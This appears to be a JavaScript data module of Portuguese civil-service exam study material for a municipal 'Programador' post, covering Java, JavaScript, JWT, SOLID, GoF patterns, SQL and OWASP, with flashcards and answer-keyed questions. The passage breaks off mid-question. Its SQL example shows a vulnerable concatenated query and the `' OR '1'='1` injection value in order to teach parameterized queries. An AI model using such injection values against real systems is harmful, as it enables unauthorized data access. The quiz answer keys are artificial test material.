window.OSASCO_DB.registerModule({
  topics: [
    // =========================================================================
    // TÓPICO 1 [PROGRAMADOR]: DESENVOLVIMENTO BACK-END E FRONT-END MODERNO
    // =========================================================================
    {
      id: "prog-backend-frontend",
      subjectId: "especificos_programador",
      cargo: "PROGRAMADOR",
      title: "Desenvolvimento Back-End e Front-End (Java, JS Assíncrono, DOM, JSON e JWT)",
      summary: [
        "Java e Back-End Corporativo: JVM (compila .java em bytecode .class independente de plataforma), Tratamento de Exceções (try-catch-finally; Checked Exceptions exigem tratamento/throws em tempo de compilação; Unchecked/RuntimeException ocorrem em execução), Collections (List = ordenada com duplicatas, ex: ArrayList; Set = sem duplicatas, ex: HashSet; Map = chave-valor, ex: HashMap), Interfaces vs. Classes Abstratas (uma classe implementa múltiplas interfaces, mas estende apenas uma superclasse).",
        "JavaScript Moderno (ES6+) e Front-End: Escopo de bloco (`let` e `const` vs. `var` com escopo de função e hoisting), Arrow Functions (`() => {}`), Desestruturação (`const { nome } = obj`), Spread/Rest (`...`), Métodos funcionais de Array (`map` transforma, `filter` filtra, `reduce` acumula).",
        "Programação Assíncrona: Event Loop, Promises (estados: Pending, Fulfilled, Rejected) e `async / await` com `try / catch` para consumo de APIs via `fetch()`.",
        "Manipulação de DOM e Eventos: `document.querySelector()`, `addEventListener('click', fn)`, Event Bubbling (propagação do elemento filho para os pais) e `event.preventDefault()`.",
        "Autenticação Stateless com JWT (JSON Web Token): formado por 3 partes separadas por ponto (`Header.Payload.Signature`) codificadas em Base64Url. Atenção: o Payload do JWT é apenas codificado em Base64 (NÃO é criptografado por padrão — nunca guarde senhas nele!), enquanto a Signature garante a integridade/autenticidade do token."
      ],
      example: {
        statement: "Dado o array `const notas = [4, 7, 9, 5, 8];`, escreva uma expressão encadeada em JavaScript moderno (ES6+) que filtre apenas as notas maiores ou iguais a 7 e multiplique cada nota aprovada por 10.",
        solution: "const resultado = notas\n  .filter(n => n >= 7)   // [7, 9, 8]\n  .map(n => n * 10);     // [70, 90, 80]\n// Saída: [70, 90, 80]"
      },
      flashcards: [
        {
          q: "Quais são as 3 partes de um JWT (JSON Web Token) e por que não se deve colocar senhas no Payload?",
          a: "Header, Payload e Signature (separados por pontos). O Payload é apenas codificado em Base64Url (facilmente decodificável por qualquer pessoa), não criptografado."
        },
        {
          q: "Em JavaScript, qual a diferença entre os métodos de array `map()` e `filter()`?",
          a: "`map()` transforma cada elemento e retorna um novo array do MESMO tamanho. `filter()` seleciona apenas os elementos que passam em um teste booleano, retornando um array menor ou igual."
        },
        {
          q: "Em Java, qual a diferença entre `List`, `Set` e `Map` na Collections Framework?",
          a: "`List` mantém ordem de inserção e permite duplicatas. `Set` não permite elementos duplicados. `Map` armazena pares chave-valor (chaves únicas)."
        }
      ]
    },

    // =========================================================================
    // TÓPICO 2 [PROGRAMADOR]: PRINCÍPIOS SOLID, PADRÕES GOF E ARQUITETURA
    // =========================================================================
    {
      id: "prog-solid-gof-arquitetura",
      subjectId: "especificos_programador",
      cargo: "PROGRAMADOR",
      title: "Princípios SOLID, Padrões de Projeto (GoF) e Arquitetura de Software",
      summary: [
        "Princípios SOLID: S — Single Responsibility (uma classe deve ter apenas um motivo para mudar); O — Open/Closed (aberta para extensão, fechada para modificação); L — Liskov Substitution (subclasses devem poder substituir suas superclasses sem quebrar o comportamento esperado); I — Interface Segregation (várias interfaces específicas são melhores que uma interface geral inchada); D — Dependency Inversion (dependa de abstrações/interfaces, não de implementações concretas).",
        "Padrões de Projeto Criacionais (GoF): Singleton (garante apenas uma única instância global de uma classe com ponto de acesso global); Factory Method (delega às subclasses a decisão de qual objeto instanciar); Abstract Factory (cria famílias de objetos relacionados sem especificar classes concretas); Builder (constrói objetos complexos passo a passo).",
        "Padrões Estruturais (GoF): Adapter (converte a interface de uma classe em outra esperada pelo cliente — 'adaptador de tomada'); Decorator (adiciona responsabilidades/comportamentos dinamicamente a um objeto sem usar herança); Facade (fornece uma interface unificada e simplificada para um subsistema complexo).",
        "Padrões Comportamentais (GoF): Strategy (define uma família de algoritmos encapsulados e intercambiáveis em tempo de execução, ex: estratégias de cálculo de frete/imposto); Observer (dependência um-para-muitos: quando um objeto muda de estado, todos os seus dependentes são notificados automaticamente — base de eventos); Command (encapsula uma solicitação como objeto, permitindo desfazer/enfileirar operações).",
        "Arquitetura de Software: MVC (Model = dados/regras de negócio, View = interface de apresentação, Controller = recebe requisições, coordena Model e escolhe a View); Arquitetura em Camadas (Presentation, Business/Service, Persistence/Repository, Database); Monolito vs. Microsserviços (serviços pequenos, independentes, implantáveis separadamente, comunicando-se via APIs leves/mensageria)."
      ],
      example: {
        statement: "Um sistema de folha de pagamento da Câmara precisa calcular descontos diferentes para servidores efetivos, comissionados e estagiários, permitindo adicionar novas regras futuras sem alterar a classe principal de processamento. Qual princípio SOLID e qual padrão GoF resolvem esse cenário?",
        solution: "• Princípio SOLID: Open/Closed Principle (OCP — Aberto/Fechado) e Dependency Inversion (DIP).\n• Padrão GoF: Strategy (cada regra de cálculo torna-se uma estratégia concreta que implementa uma interface comum `CalculoDescontoStrategy`)."
      },
      flashcards: [
        {
          q: "O que significa a letra 'D' (Dependency Inversion Principle) no acrônimo SOLID?",
          a: "Módulos de alto nível não devem depender de módulos de baixo nível; ambos devem depender de abstrações (interfaces), promovendo baixo acoplamento e injeção de dependência."
        },
        {
          q: "Qual a diferença entre os padrões estruturais GoF `Adapter` e `Facade`?",
          a: "`Adapter` faz duas interfaces incompatíveis trabalharem juntas. `Facade` simplifica uma interface complexa de um subsistema inteiro oferecendo uma fachada única de fácil uso."
        },
        {
          q: "Qual padrão comportamental GoF notifica automaticamente múltiplos objetos interessados sempre que o estado de um objeto principal é alterado?",
          a: "Padrão `Observer` (também conhecido como Publish-Subscribe / Listener)."
        }
      ]
    },

    // =========================================================================
    // TÓPICO 3 [PROGRAMADOR]: SQL AVANÇADO, SEGURANÇA WEB (OWASP) E DEVOPS
    // =========================================================================
    {
      id: "prog-sql-owasp-devops",
      subjectId: "especificos_programador",
      cargo: "PROGRAMADOR",
      title: "SQL Avançado (Índices, Views, Procedures, Triggers), OWASP Top 10 e DevOps",
      summary: [
        "Recursos Avançados de Banco de Dados: Índices (B-Tree / Hash — aceleram drasticamente consultas SELECT/WHERE/JOIN, mas tornam INSERT/UPDATE/DELETE ligeiramente mais lentos e ocupam espaço em disco); View (tabela virtual baseada em uma consulta SELECT salva; simplifica consultas e restringe visualização de colunas sensíveis); Stored Procedure (rotina armazenada e pré-compilada no SGBD que executa lógica procedural e aceita parâmetros IN/OUT); Trigger / Gatilho (procedimento disparado automaticamente antes/BEFORE ou depois/AFTER de eventos INSERT, UPDATE ou DELETE em uma tabela).",
        "Segurança Web — OWASP Top 10: 1) Broken Access Control (falha no controle de acesso — usuário acessa dados de outro usuário alterando ID na URL/IDOR); 2) Cryptographic Failures (exposição de dados sensíveis por falta de TLS/hashing forte); 3) Injection (SQL Injection, Command Injection — prevenção principal: Prepared Statements / Consultas Parametrizadas); 4) Cross-Site Scripting / XSS (injeção de scripts maliciosos no navegador da vítima — prevenção: sanitização e escape de saída HTML + Content Security Policy/CSP); 5) CSRF / Cross-Site Request Forgery (induz usuário autenticado a enviar requisição indesejada — prevenção: tokens Anti-CSRF e cookies `SameSite=Strict/Lax`).",
        "Armazenamento Seguro de Senhas: NUNCA use MD5 ou SHA-1 puros (vulneráveis a Rainbow Tables e força bruta rápida). Utilize algoritmos lentos adaptativos com Salt automático: `bcrypt`, `Argon2id` ou `PBKDF2`.",
        "DevOps, CI/CD e Containers: CI (Continuous Integration — integração contínua de código no repositório com build e testes automatizados a cada commit); CD (Continuous Delivery — entrega contínua pronta para deploy após aprovação; Continuous Deployment — implantação totalmente automática em produção). Dockerfile (`FROM`, `WORKDIR`, `COPY`, `RUN`, `EXPOSE`, `CMD`/`ENTRYPOINT`) e Docker Compose (orquestra múltiplos containers via `docker-compose.yml`)."
      ],
      example: {
        statement: "Por que o código vulnerável `sql = \"SELECT * FROM users WHERE login = '\" + user + \"'\"` permite SQL Injection, e como corrigi-lo definitivamente?",
        solution: "Porque a entrada do usuário é concatenada diretamente na string SQL, permitindo que caracteres como `' OR '1'='1` alterem a estrutura lógica do comando.\nCorreção: Utilizar Consultas Parametrizadas (Prepared Statements / Bind Parameters), onde os dados são enviados separadamente do comando SQL e nunca interpretados como código."
      },
      flashcards: [
        {
          q: "Qual é a principal defesa contra ataques de SQL Injection em aplicações?",
          a: "O uso de Prepared Statements (Consultas Parametrizadas / Bind Variables), separando a estrutura do comando SQL dos parâmetros fornecidos pelo usuário."
        },
        {
          q: "Qual a diferença entre Stored Procedure e Trigger no Banco de Dados?",
          a: "Stored Procedure é invocada explicitamente (via CALL/EXEC) pela aplicação ou usuário. Trigger (gatilho) é disparado AUTOMATICAMENTE pelo SGBD em resposta a um evento DML (INSERT, UPDATE ou DELETE)."
        },
        {
          q: "Qual a diferença entre Continuous Delivery (Entrega Contínua) e Continuous Deployment (Implantação Contínua)?",
          a: "Continuous Delivery deixa o código testado e pronto para ir à produção, exigindo aprovação manual final. Continuous Deployment implanta automaticamente em produção toda alteração que passa nos testes automatizados."
        }
      ]
    }
  ],

  traps: [
    {
      id: "trap-prog-jwt-01",
      subjectId: "especificos_programador",
      topicId: "prog-backend-frontend",
      cargo: "PROGRAMADOR",
      trap: "Achar que o Payload de um JWT padrão (JWS) é criptografado e oculta dados confidenciais.",
      example: "Armazenar senha ou CPF sigiloso no payload do JWT achando que ninguém consegue ler sem a chave secreta.",
      howToAvoid: "O Payload do JWT é apenas Base64Url! Qualquer pessoa pode decodificá-lo em segundos. A chave secreta serve apenas para validar a ASSINATURA (integridade)."
    },
    {
      id: "trap-prog-idx-01",
      subjectId: "especificos_programador",
      topicId: "prog-sql-owasp-devops",
      cargo: "PROGRAMADOR",
      trap: "Afirmar que criar índices em todas as colunas acelera também operações de escrita (INSERT/UPDATE/DELETE).",
      example: "Marcar que índices melhoram o desempenho de inserções em massa.",
      howToAvoid: "Índices aceleram LEITURAS (SELECT/WHERE/JOIN), mas tornam ESCRITAS (INSERT/UPDATE/DELETE) mais lentas porque o SGBD precisa atualizar a árvore do índice a cada alteração."
    },
    {
      id: "trap-prog-xss-01",
      subjectId: "especificos_programador",
      topicId: "prog-sql-owasp-devops",
      cargo: "PROGRAMADOR",
      trap: "Confundir XSS (Cross-Site Scripting) com SQL Injection.",
      example: "Achar que XSS injeta comandos no servidor de banco de dados.",
      howToAvoid: "SQL Injection ataca o BANCO DE DADOS no back-end. XSS injeta JavaScript malicioso para ser executado no NAVEGADOR de outros usuários."
    }
  ],

  questions: [
    // --- 10 QUESTÕES [PROGRAMADOR]: BACK-END E FRONT-END ---
    {
      id: "q-prog-dev-01",
      subjectId: "especificos_programador",
      topicId: "prog-backend-frontend",
      cargo: "PROGRAMADOR",
      source: "Inédita — Estilo Avança SP",
      isTrap: true,
      stem: "Sobre o padrão JSON Web Token (JWT — RFC 7519) amplamente utilizado para autenticação em APIs REST, assinale a alternativa CORRETA.",
      options: [
        "O Payload de um JWT padrão (JWS) é criptografado com AES-256, impedindo sua leitura sem a chave privada do servidor.",
        "Um JWT é composto por três partes separadas por pontos: Header, Payload e Signature, sendo o Payload codificado em Base64Url.",
        "O JWT exige obrigatoriamente o armazenamento de sessão em memória RAM no servidor (stateful).",
        "A Signature do JWT tem como única função comprimir o tamanho do cabeçalho HTTP.",
        "Senhas em texto claro devem ser armazenadas no Payload do JWT para facilitar a reautenticação."
      ],
      answerIndex: 1,
      explanations: [
        "Errada: no JWS padrão, Header e Payload são apenas codificados em Base64Url, não criptografados (criptografia só ocorre no JWE).",
        "Correta: estrutura `xxxxx.yyyyy.zzzzz` (Header.Payload.Signature), permitindo autenticação stateless verificável pela assinatura.",
        "Errada: JWT é projetado justamente para autenticação stateless (sem estado de sessão no servidor).",
        "Errada: a assinatura garante integridade e autenticidade do token.",
        "Errada: jamais se deve armazenar senhas no payload do JWT."
      ]
    },
    {
      id: "q-prog-dev-02",
      subjectId: "especificos_programador",
      topicId: "prog-backend-frontend",
      cargo: "PROGRAMADOR",
      source: "Inédita — Estilo Avança SP",
      isTrap: false,
      stem: "Em JavaScript (ES6+), qual será a saída exibida no console pelo código abaixo?\n`const nums = [1, 2, 3, 4];`\n`const res = nums.filter(x => x % 2 === 0).map(x => x * 3);`\n`console.log(res);`",
      options: [
        "[3, 6, 9, 12]",
        "[6, 12]",
        "[3, 9]",
        "[2, 4]",
        "18"
      ],
      answerIndex: 1,
      explanations: [
        "Errada: não filtrou os números pares.",
        "Correta: `filter(x => x % 2 === 0)` seleciona `[2, 4]`; em seguida `map(x => x * 3)` multiplica cada um por 3, resultando em `[6, 12]`.",
        "Errada: filtrou os ímpares em vez dos pares.",
        "Errada: resultado apenas do `filter`, sem aplicar o `map`.",
        "Errada: seria a soma (reduce)."
      ]
    },
    {
      id: "q-prog-dev-03",
      subjectId: "especificos_programador",
      topicId: "prog-backend-frontend",
      cargo: "PROGRAMADOR",
      source: "Inédita — Estilo Avança SP",
      isTrap: false,
      stem: "Na plataforma Java, uma classe concreta pode:",
      options: [
        "Estender múltiplas classes concretas simultaneamente.",
        "Estender no máximo uma superclasse e implementar múltiplas interfaces.",
        "Implementar apenas uma única interface.",
        "Instanciar diretamente uma classe declarada como `abstract` sem subclasse.",
        "Sobrescrever métodos declarados como `final` na superclasse."
      ],
      answerIndex: 1,
      explanations: [
        "Errada: Java não suporta herança múltipla de classes (evita o problema do diamante).",
        "Correta: Java suporta herança simples de classe (`extends`) e implementação múltipla de interfaces (`implements`).",
        "Errada: pode implementar quantas interfaces forem necessárias, separadas por vírgula.",
        "Errada: classes abstratas não podem ser instanciadas diretamente com `new`.",
        "Errada: métodos `final` não podem ser sobrescritos."
      ]
    },
    {
      id: "q-prog-dev-04",
      subjectId: "especificos_programador",
      topicId: "prog-backend-frontend",
      cargo: "PROGRAMADOR",
      source: "Inédita — Estilo Avança SP",
      isTrap: false,
      stem: "No desenvolvimento Front-End com JavaScript, ao utilizar `async / await` para aguardar a resolução de uma Promise retornada por `fetch()`, qual estrutura deve ser empregada para capturar erros de rede ou rejeições da Promise?",
      options: [
        "if / else",
        "try / catch",
        "switch / case",
        "for / of",
        "throw / return"
      ],
      answerIndex: 1,
      explanations: [
        "Errada: estrutura condicional síncrona.",
        "Correta: dentro de funções `async`, exceções e Promises rejeitadas no `await` são tratadas de forma limpa com blocos `try { ... } catch (err) { ... }`.",
        "Errada: seleção múltipla.",
        "Errada: laço de iteração.",
        "Errada: comandos de lançamento e retorno."
      ]
    },
    {
      id: "q-prog-dev-05",
      subjectId: "especificos_programador",
      topicId: "prog-backend-frontend",
      cargo: "PROGRAMADOR",
      source: "Inédita — Estilo Avança SP",
      isTrap: false,
      stem: "Na Java Collections Framework, qual implementação armazena pares de chave e valor sem garantir ordem de inserção, oferecendo tempo médio O(1) para operações de busca (`get`) e inserção (`put`)?",
      options: [
        "ArrayList",
        "LinkedList",
        "HashMap",
        "TreeSet",
        "PriorityQueue"
      ],
      answerIndex: 2,
      explanations: [
        "Errada: lista indexada baseada em array dinâmico.",
        "Errada: lista duplamente encadeada.",
        "Correta: `HashMap` utiliza tabela de espalhamento (hash table) para armazenar pares chave-valor com acesso médio constante O(1).",
        "Errada: conjunto ordenado baseado em árvore rubro-negra O(log n).",
        "Errada: fila de prioridade baseada em heap."
      ]
    },
    {
      id: "q-prog-dev-06",
      subjectId: "especificos_programador",
      topicId: "prog-backend-frontend",
      cargo: "PROGRAMADOR",
      source: "Inédita — Estilo Avança SP",
      isTrap: false,
      stem: "Em JavaScript, qual é a diferença fundamental entre declarar uma variável com `let` e declará-la com `const`?",
      options: [
        "`let` tem escopo global, enquanto `const` tem escopo de função.",
        "`let` permite reatribuição de valor à variável, enquanto `const` impede a reatribuição da referência (embora propriedades internas de um objeto `const` ainda possam ser mutadas).",
        "`const` torna objetos e arrays completamente imutáveis em profundidade.",
        "`let` só aceita números e `const` só aceita strings.",
        "Não há qualquer diferença entre `let` e `const`."
      ],
      answerIndex: 1,
      explanations: [
        "Errada: ambas possuem escopo de bloco (`{ }`).",
        "Correta: `const` cria uma ligação constante (não pode receber novo `=`), mas se apontar para um objeto/array, seus atributos internos continuam mutáveis (salvo uso de `Object.freeze()`).",
        "Errada: imutabilidade profunda não é garantida apenas por `const`.",
        "Errada: JS tem tipagem dinâmica.",
        "Errada: há diferença clara quanto à reatribuição."
      ]
    },
    {
      id: "q-prog-dev-07",
      subjectId: "especificos_programador",
      topicId: "prog-backend-frontend",
      cargo: "PROGRAMADOR",
      source: "Inédita — Estilo Avança SP",
      isTrap: false,
      stem: "No DOM (Document Object Model) do navegador, quando um evento de clique ocorre em um botão (`<button>`) dentro de uma `<div>`, e esse evento se propaga do elemento alvo para seus elementos ancestrais (`<button>` → `<div>` → `<body>`), esse comportamento é denominado:",
      options: [
        "Event Hoisting.",
        "Event Bubbling.",
        "Event Debouncing.",
        "Event Throttling.",
        "Event Injection."
      ],
      answerIndex: 1,
      explanations: [
        "Errada: hoisting refere-se à elevação de declarações em JS.",
        "Correta: Event Bubbling (borbulhamento) propaga o evento de baixo para cima na árvore DOM (podendo ser interrompido com `event.stopPropagation()`).",
        "Errada: técnica de atrasar execução até cessarem chamadas repetidas.",
        "Errada: técnica de limitar frequência máxima de execução.",
        "Errada: termo inexistente."
      ]
    },
    {
      id: "q-prog-dev-08",
      subjectId: "especificos_programador",
      topicId: "prog-backend-frontend",
      cargo: "PROGRAMADOR",
      source: "Inédita — Estilo Avança SP",
      isTrap: false,
      stem: "No formato de intercâmbio de dados JSON (JavaScript Object Notation), qual dos tipos de dados abaixo NÃO é suportado nativamente pela especificação oficial?",
      options: [
        "String (entre aspas duplas).",
        "Number.",
        "Boolean (`true` / `false`).",
        "Function (funções executáveis).",
        "Array e Object."
      ],
      answerIndex: 3,
      explanations: [
        "Errada: strings com aspas duplas são válidas.",
        "Errada: números são válidos.",
        "Errada: booleanos são válidos.",
        "Correta: JSON é um formato puramente textual de dados (suporta string, number, boolean, null, object e array); funções e comentários não são permitidos.",
        "Errada: arrays e objetos são estruturas centrais do JSON."
      ]
    },
    {
      id: "q-prog-dev-09",
      subjectId: "especificos_programador",
      topicId: "prog-backend-frontend",
      cargo: "PROGRAMADOR",
      source: "Inédita — Estilo Avança SP",
      isTrap: false,
      stem: "Em Java, uma exceção que herda de `RuntimeException` (como `NullPointerException` ou `IllegalArgumentException`) é classificada como:",
      options: [
        "Checked Exception (verificada obrigatoriamente pelo compilador).",
        "Unchecked Exception (não verificada em tempo de compilação).",
        "Error fatal da JVM fora do controle da aplicação.",
        "Exceção de sintaxe léxica.",
        "Exceção exclusiva de entrada/saída de arquivos."
      ],
      answerIndex: 1,
      explanations: [
        "Errada: Checked Exceptions herdam diretamente de `Exception` (excluindo `RuntimeException`), como `IOException` e `SQLException`.",
        "Correta: subclasses de `RuntimeException` são Unchecked Exceptions, não exigindo cláusula `throws` obrigatória na assinatura do método.",
        "Errada: `Error` (como `OutOfMemoryError`) é hierarquia separada.",
        "Errada: erros de sintaxe impedem a compilação.",
        "Errada: `IOException` é Checked."
      ]
    },
    {
      id: "q-prog-dev-10",
      subjectId: "especificos_programador",
      topicId: "prog-backend-frontend",
      cargo: "PROGRAMADOR",
      source: "Inédita — Estilo Avança SP",
      isTrap: false,
      stem: "Qual mecanismo HTTP permite que um navegador autorize uma aplicação Front-End hospedada em `https://portal.osasco.sp.leg.br` a consumir uma API REST hospedada em outro subdomínio (`https://api.osasco.sp.leg.br`)?",
      options: [
        "CORS (Cross-Origin Resource Sharing).",
        "DNSSEC.",
        "DHCP Relay.",
        "RAID 10.",
        "ARP Spoofing."
      ],
      answerIndex: 0,
      explanations: [
        "Correta: CORS utiliza cabeçalhos HTTP (como `Access-Control-Allow-Origin`) para relaxar de forma controlada a política de mesma origem (Same-Origin Policy) dos navegadores.",
        "Errada: extensão de segurança do DNS.",
        "Errada: encaminhamento de pacotes DHCP.",
        "Errada: armazenamento redundante.",
        "Errada: ataque de rede."
      ]
    },

    // --- 10 QUESTÕES [PROGRAMADOR]: SOLID, PADRÕES GOF E ARQUITETURA ---
    {
      id: "q-prog-gof-01",
      subjectId: "especificos_programador",
      topicId: "prog-solid-gof-arquitetura",
      cargo: "PROGRAMADOR",
      source: "Inédita — Estilo Avança SP",
      isTrap: false,
      stem: "De acordo com os princípios SOLID da Programação Orientada a Objetos, o Princípio Aberto/Fechado (Open/Closed Principle — OCP) estabelece que:",
      options: [
        "Toda classe deve ter todos os seus atributos declarados como públicos.",
        "Entidades de software (classes, módulos, funções) devem estar abertas para extensão, mas fechadas para modificação.",
        "Uma classe deve possuir múltiplas responsabilidades para reduzir o número de arquivos.",
        "Subclasses nunca devem implementar interfaces.",
        "Módulos de alto nível devem instanciar diretamente classes concretas de baixo nível."
      ],
      answerIndex: 1,
      explanations: [
        "Errada: viola o encapsulamento.",
        "Correta: o OCP preconiza adicionar novos comportamentos estendendo abstrações (polimorfismo/interfaces) sem alterar código-fonte já testado e estável.",
        "Errada: viola o Princípio da Responsabilidade Única (SRP).",
        "Errada: contraria boas práticas de abstração.",
        "Errada: viola a Inversão de Dependência (DIP)."
      ]
    },
    {
      id: "q-prog-gof-02",
      subjectId: "especificos_programador",
      topicId: "prog-solid-gof-arquitetura",
      cargo: "PROGRAMADOR",
      source: "Inédita — Estilo Avança SP",
      isTrap: false,
      stem: "Qual padrão de projeto criacional (GoF) tem como objetivo garantir que uma classe tenha apenas UMA única instância em toda a aplicação e fornecer um ponto de acesso global a ela?",
      options: [
        "Factory Method.",
        "Singleton.",
        "Prototype.",
        "Builder.",
        "Adapter."
      ],
      answerIndex: 1,
      explanations: [
        "Errada: delega criação de objetos a subclasses.",
        "Correta: Singleton restringe a instanciação de uma classe a um único objeto (construtor privado + método estático `getInstance()`).",
        "Errada: cria objetos por clonagem de protótipos.",
        "Errada: constrói objetos complexos passo a passo.",
        "Errada: padrão estrutural de compatibilização de interfaces."
      ]
    },
    {
      id: "q-prog-gof-03",
      subjectId: "especificos_programador",
      topicId: "prog-solid-gof-arquitetura",
      cargo: "PROGRAMADOR",
      source: "Inédita — Estilo Avança SP",
      isTrap: false,
      stem: "Um desenvolvedor precisa integrar uma biblioteca legada de geração de relatórios XML a um novo sistema que espera receber dados através de uma interface `RelatorioExportavel` incompatível com a assinatura da biblioteca antiga. Qual padrão de projeto estrutural (GoF) deve ser aplicado?",
      options: [
        "Observer.",
        "Adapter.",
        "Singleton.",
        "Iterator.",
        "Memento."
      ],
      answerIndex: 1,
      explanations: [
        "Errada: padrão comportamental de notificação de eventos.",
        "Correta: o padrão estrutural `Adapter` atua como tradutor entre duas interfaces incompatíveis sem alterar o código legado.",
        "Errada: padrão criacional de instância única.",
        "Errada: percorre coleções sequencialmente.",
        "Errada: salva e restaura estados anteriores de um objeto."
      ]
    },
    {
      id: "q-prog-gof-04",
      subjectId: "especificos_programador",
      topicId: "prog-solid-gof-arquitetura",
      cargo: "PROGRAMADOR",
      source: "Inédita — Estilo Avança SP",
      isTrap: false,
      stem: "Na arquitetura MVC (Model-View-Controller), qual componente é responsável por receber as requisições do usuário, interagir com a camada de regras de negócio/dados e selecionar qual interface será exibida como resposta?",
      options: [
        "Model.",
        "View.",
        "Controller.",
        "Database Trigger.",
        "CSS Stylesheet."
      ],
      answerIndex: 2,
      explanations: [
        "Errada: Model representa os dados, estado e regras de domínio.",
        "Errada: View é responsável apenas pela renderização/apresentação visual.",
        "Correta: Controller atua como mediador entre as entradas do usuário, o Model e a View.",
        "Errada: mecanismo de banco de dados.",
        "Errada: folha de estilos."
      ]
    },
    {
      id: "q-prog-gof-05",
      subjectId: "especificos_programador",
      topicId: "prog-solid-gof-arquitetura",
      cargo: "PROGRAMADOR",
      source: "Inédita — Estilo Avança SP",
      isTrap: false,
      stem: "O princípio SOLID que afirma que 'clientes não devem ser forçados a depender de interfaces que não utilizam' (recomendando dividir interfaces grandes e genéricas em interfaces menores e coesas) é o:",
      options: [
        "Single Responsibility Principle (SRP).",
        "Liskov Substitution Principle (LSP).",
        "Interface Segregation Principle (ISP).",
        "Dependency Inversion Principle (DIP).",
        "Open/Closed Principle (OCP)."
      ],
      answerIndex: 2,
      explanations: [
        "Errada: trata de responsabilidade única da classe.",
        "Errada: trata da substituibilidade de subtipos.",
        "Correta: Interface Segregation Principle (ISP — letra 'I' do SOLID).",
        "Errada: trata de depender de abstrações.",
        "Errada: trata de extensão sem modificação."
      ]
    },
    {
      id: "q-prog-gof-06",
      subjectId: "especificos_programador",
      topicId: "prog-solid-gof-arquitetura",
      cargo: "PROGRAMADOR",
      source: "Inédita — Estilo Avança SP",
      isTrap: false,
      stem: "Qual padrão de projeto comportamental (GoF) permite encapsular diferentes algoritmos de cálculo de tributos municipais em classes separadas e intercambiáveis em tempo de execução, eliminando extensos blocos condicionais (`if/else` ou `switch`)?",
      options: [
        "Strategy.",
        "Facade.",
        "Composite.",
        "Flyweight.",
        "Bridge."
      ],
      answerIndex: 0,
      explanations: [
        "Correta: o padrão `Strategy` define uma família de algoritmos, encapsula cada um e os torna intercambiáveis.",
        "Errada: estrutural de simplificação de subsistema.",
        "Errada: estrutural para hierarquias em árvore.",
        "Errada: estrutural de compartilhamento de memória para muitos objetos finos.",
        "Errada: estrutural que desacopla abstração de implementação."
      ]
    },
    {
      id: "q-prog-gof-07",
      subjectId: "especificos_programador",
      topicId: "prog-solid-gof-arquitetura",
      cargo: "PROGRAMADOR",
      source: "Inédita — Estilo Avança SP",
      isTrap: false,
      stem: "Sobre o padrão estrutural `Facade` (Fachada), assinale a alternativa CORRETA.",
      options: [
        "Fornece uma interface unificada e simplificada para um conjunto complexo de interfaces em um subsistema.",
        "Impede que qualquer classe do subsistema seja acessada diretamente se necessário.",
        "Serve exclusivamente para criar cópias profundas de objetos.",
        "Substitui o banco de dados relacional por arquivos XML.",
        "Garante que cada requisição HTTP abra uma nova thread."
      ],
      answerIndex: 0,
      explanations: [
        "Correta: Facade reduz a complexidade de comunicação com subsistemas ricos ao expor uma fachada de alto nível mais fácil de usar.",
        "Errada: o Facade não bloqueia o acesso direto às classes internas caso um cliente avançado precise.",
        "Errada: isso é Prototype.",
        "Errada: incorreto.",
        "Errada: incorreto."
      ]
    },
    {
      id: "q-prog-gof-08",
      subjectId: "especificos_programador",
      topicId: "prog-solid-gof-arquitetura",
      cargo: "PROGRAMADOR",
      source: "Inédita — Estilo Avança SP",
      isTrap: false,
      stem: "Na arquitetura de Microsserviços, em comparação com uma arquitetura Monolítica tradicional, uma vantagem característica é:",
      options: [
        "Ausência total de latência de rede entre os módulos do sistema.",
        "Possibilidade de escalar e implantar (deploy) cada serviço de forma independente, inclusive utilizando stacks tecnológicas distintas.",
        "Dispensa completa de monitoramento distribuído e automação de deploy.",
        "Uso obrigatório de uma única tabela compartilhada para todos os serviços.",
        "Simplicidade máxima para transações ACID distribuídas entre dezenas de serviços."
      ],
      answerIndex: 1,
      explanations: [
        "Errada: microsserviços introduzem comunicação via rede (HTTP/gRPC/mensageria), aumentando latência.",
        "Correta: autonomia de deploy, escalabilidade granular por serviço e liberdade tecnológica são marcas centrais de microsserviços.",
        "Errada: microsserviços exigem mais observabilidade e CI/CD.",
        "Errada: cada microsserviço deve ser dono de seu próprio banco/esquema (Database per Service).",
        "Errada: transações distribuídas são mais complexas (usa-se padrão Saga/consistência eventual)."
      ]
    },
    {
      id: "q-prog-gof-09",
      subjectId: "especificos_programador",
      topicId: "prog-solid-gof-arquitetura",
      cargo: "PROGRAMADOR",
      source: "Inédita — Estilo Avança SP",
      isTrap: false,
      stem: "Qual padrão de projeto estrutural permite anexar dinamicamente novas funcionalidades ou responsabilidades a um objeto em tempo de execução, envolvendo-o em objetos 'envoltórios' (wrappers) como alternativa flexível à herança estática?",
      options: [
        "Decorator.",
        "Singleton.",
        "Template Method.",
        "Mediator.",
        "State."
      ],
      answerIndex: 0,
      explanations: [
        "Correta: o padrão `Decorator` adiciona comportamentos dinamicamente por composição/empilhamento (ex: `new BufferedInputStream(new FileInputStream(...))` em Java).",
        "Errada: criacional de instância única.",
        "Errada: comportamental baseado em herança de esqueleto de algoritmo.",
        "Errada: comportamental de centralização de comunicação entre colegas.",
        "Errada: comportamental de mudança de comportamento conforme estado interno."
      ]
    },
    {
      id: "q-prog-gof-10",
      subjectId: "especificos_programador",
      topicId: "prog-solid-gof-arquitetura",
      cargo: "PROGRAMADOR",
      source: "Inédita — Estilo Avança SP",
      isTrap: false,
      stem: "De acordo com o Princípio da Substituição de Liskov (LSP — letra 'L' do SOLID):",
      options: [
        "Objetos de uma classe derivada devem poder substituir objetos de sua classe base sem alterar a correção/integridade do programa.",
        "Classes base devem conhecer todos os detalhes internos de suas subclasses.",
        "Interfaces devem conter pelo menos dez métodos abstratos.",
        "A herança deve sempre ser preferida em relação à composição.",
        "Métodos sobrescritos devem lançar exceções mais genéricas e restritivas."
      ],
      answerIndex: 0,
      explanations: [
        "Correta: definição clássica de Barbara Liskov — se S é subtipo de T, objetos do tipo T podem ser substituídos por objetos do tipo S sem quebrar as propriedades esperadas do sistema.",
        "Errada: superclasses não devem depender de subclasses.",
        "Errada: contraria o ISP.",
        "Errada: favorece-se composição sobre herança.",
        "Errada: viola o contrato da superclasse."
      ]
    },

    // --- 10 QUESTÕES [PROGRAMADOR]: SQL AVANÇADO, OWASP TOP 10 E DEVOPS ---
    {
      id: "q-prog-sec-01",
      subjectId: "especificos_programador",
      topicId: "prog-sql-owasp-devops",
      cargo: "PROGRAMADOR",
      source: "Inédita — Estilo Avança SP",
      isTrap: true,
